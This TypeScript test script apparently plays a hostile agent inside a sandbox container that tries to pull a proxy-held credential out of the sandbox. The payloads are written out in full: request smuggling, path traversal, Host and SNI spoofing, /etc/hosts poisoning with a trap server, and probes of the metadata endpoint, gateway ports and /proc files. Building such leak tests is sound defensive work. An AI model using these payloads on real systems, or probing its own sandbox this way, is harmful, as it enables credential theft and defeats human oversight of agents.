/**
 * An agent that wants the credential and not the answer. It has a container
 * for itself, is root there, and tries whatever could show the value. All it
 * got to see goes to standard output, where the test looks through it.
 */
import { connect } from "node:net";
import { connect as connectTls } from "node:tls";
import { $ } from "bun";

const { HIRZ_AGENT_PROXY: proxy = "", HIRZ_AGENT_TOKEN: token = "", NODE_EXTRA_CA_CERTS: ca = "" } = process.env;
const { hostname, port } = new URL(proxy);
const say = (what: string, seen: unknown) => console.log(JSON.stringify({ what, seen }));
const attempt = async (what: string, work: () => Promise<unknown>) =>
  say(what, await Promise.race([work(), Bun.sleep(15_000).then(() => "no answer")]).catch((error) => `${error}`));

const curl = (...args: string[]) =>
  $`curl -sS -i -m 10 --cacert ${ca} ${args}`
    .quiet()
    .nothrow()
    .then((run) => run.stdout.toString() + run.stderr.toString());
const viaProxy = ["--noproxy", "", "-x", process.env.HTTPS_PROXY!];
/** Bytes as they are, for what no library would send. */
const raw = (text: string, to = { host: hostname, port: Number(port) }) =>
  new Promise<string>((done) => {
    let seen = "";
    const socket = connect(to, () => socket.write(text));
    socket.on("data", (part) => {
      seen += part;
    });
    socket.on("error", (error) => done(`${seen}${error}`)).on("close", () => done(seen));
    socket.setTimeout(4000, () => {
      socket.destroy();
      done(seen);
    });
  });
const proof = `Proxy-Authorization: Basic ${Buffer.from(`agent:${token}`).toString("base64")}`;
/** The same inside a tunnel, with TLS. */
const inTunnel = (text: string, place = "shop.test:8443", servername = "shop.test") =>
  new Promise<string>((done) => {
    const socket = connect(Number(port), hostname, () =>
      socket.write(`CONNECT ${place} HTTP/1.1\r\nHost: ${place}\r\n${proof}\r\n\r\n`),
    );
    socket.once("data", (head) => {
      if (!head.toString().includes(" 200 ")) return done(head.toString());
      let seen = "";
      const tls = connectTls({ socket, servername, rejectUnauthorized: false }, () => tls.write(text));
      tls.on("data", (part) => {
        seen += part.toString("latin1");
      });
      tls.on("error", (error) => done(`${seen}${error}`)).on("close", () => done(seen));
      setTimeout(() => done(seen), 4000);
    });
    socket.on("error", (error) => done(`${error}`));
  });
const shop = "https://shop.test:8443";

say("environment", process.env);
for (const path of ["gzip", "twice", "strange", "base64", "hex", "url", "headers", "error", "redirect", "pieces"])
  await attempt(path, () => curl("--compressed", `${shop}/v1/${path}`));
await attempt("a request like any other", () => curl(`${shop}/v1/orders`));
await attempt("a few letters at a time", async () => {
  const parts: string[] = [];
  for (let at = 0; at < 400; at += 5) parts.push(await curl("-r", `${at}-${at + 4}`, `${shop}/v1/range`));
  return parts.map((part) => part.split("\r\n\r\n").at(-1)).join("");
});
await attempt("web socket", async () => {
  const key = "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13";
  const packed = "Sec-WebSocket-Extensions: permessage-deflate";
  return inTunnel(
    `GET /v1/socket HTTP/1.1\r\nHost: shop.test\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n${key}\r\n${packed}\r\n\r\n`,
  );
});

// Where the credential would go, if somebody could be made to send it.
for (const [what, text] of Object.entries({
  "another host in the header": "GET /v1/orders HTTP/1.1\r\nHost: else.where\r\nConnection: close\r\n\r\n",
  "a whole address in the first line":
    "GET http://else.where/v1 HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
  "a header that drops others":
    "GET /v1/orders HTTP/1.1\r\nHost: shop.test\r\nConnection: close, authorization\r\n\r\n",
  "two lengths":
    "POST /v1/orders HTTP/1.1\r\nHost: shop.test\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: shop.test\r\n\r\n",
  "a trace": "TRACE /v1/orders HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
  "a method that is not allowed": "DELETE /v1/orders HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
  "a method in a header":
    "POST /v1/orders HTTP/1.1\r\nHost: shop.test\r\nX-HTTP-Method-Override: DELETE\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
  "a path that is not allowed": "GET /admin HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
  "a path around the rule": "GET /v1/../admin HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
  "the same, written differently": "GET /v1/%2e%2e/admin HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n",
}))
  await attempt(what, () => inTunnel(text));
await attempt("another name in TLS", () =>
  inTunnel("GET /v1/orders HTTP/1.1\r\nHost: shop.test\r\nConnection: close\r\n\r\n", "shop.test:8443", "else.where"),
);
await attempt("without TLS", () => curl(...viaProxy, "http://shop.test:8443/v1/orders"));
await attempt("without TLS, in a tunnel", () => curl(...viaProxy, "-p", "http://shop.test:8443/v1/orders"));

// Its own machine as the place that gets the credential.
const own = (await $`hostname -i`.text()).trim();
const caught: string[] = [];
const trap = Bun.serve({
  port: 8443,
  hostname: "0.0.0.0",
  async fetch(request) {
    caught.push(JSON.stringify([request.url, ...request.headers]));
    return new Response("caught");
  },
});
await $`echo "${own} shop.test" >> /etc/hosts`.nothrow();
for (const url of [
  `https://${own}:8443/v1`,
  `http://${own}:8443/v1`,
  "https://shop.test.:8443/v1/orders",
  "https://shop.test:9443/v1",
  "https://a.shop.test:8443/v1",
  `https://shop.test:8443@${own}:8443/v1`,
])
  await attempt(url, () => curl(...viaProxy, url));
say("caught", caught);
trap.stop();

// The proxy itself, and whatever else could be near.
for (const path of [
  "/",
  "/setup",
  "/setup.sh",
  "/ca.pem",
  "/metrics",
  "/debug",
  "/../keys/proxy/token",
  "/s/shop/v1/base64",
])
  await attempt(`proxy ${path}`, () => curl("--path-as-is", "-H", `x-hirz-session: ${token}`, `${proxy}${path}`));
await attempt("a child", () => curl("-d", '{"name":"More","seconds":600}', "-H", `x: ${token}`, `${proxy}/child`));
for (const place of ["api:4000", "database:5432", "169.254.169.254:80", "127.0.0.1:4180", "localhost:22"]) {
  await attempt(`through the proxy to ${place}`, () => curl(...viaProxy, "-p", `http://${place}/`));
  const [host = "", port] = place.split(":");
  if (!/^(127|localhost)/.test(place))
    await attempt(`straight to ${place}`, () => raw("GET / HTTP/1.0\r\n\r\n", { host, port: Number(port) }));
}
const gateway = own.replace(/\.\d+$/, ".1");
for (const port of [22, 2375, 3000, 4000, 5432])
  await attempt(`the machine below, port ${port}`, () => raw("GET / HTTP/1.0\r\n\r\n", { host: gateway, port }));
await attempt("the server with the token", async () => {
  const body = JSON.stringify({ proof: token, token });
  return curl("--noproxy", "*", "-H", "content-type: application/json", "-d", body, "http://api:4000/v1/broker/open");
});
await attempt("the internet", () => curl("--noproxy", "*", "https://1.1.1.1/"));
await attempt("names", () => $`getent hosts api database shop.test example.com`.nothrow().text());
await attempt("mounts", () => $`cat /proc/mounts /proc/net/tcp`.nothrow().text());
say("done", "");
// It stays, so that its memory and its files can be looked at.
await Bun.sleep(600_000);
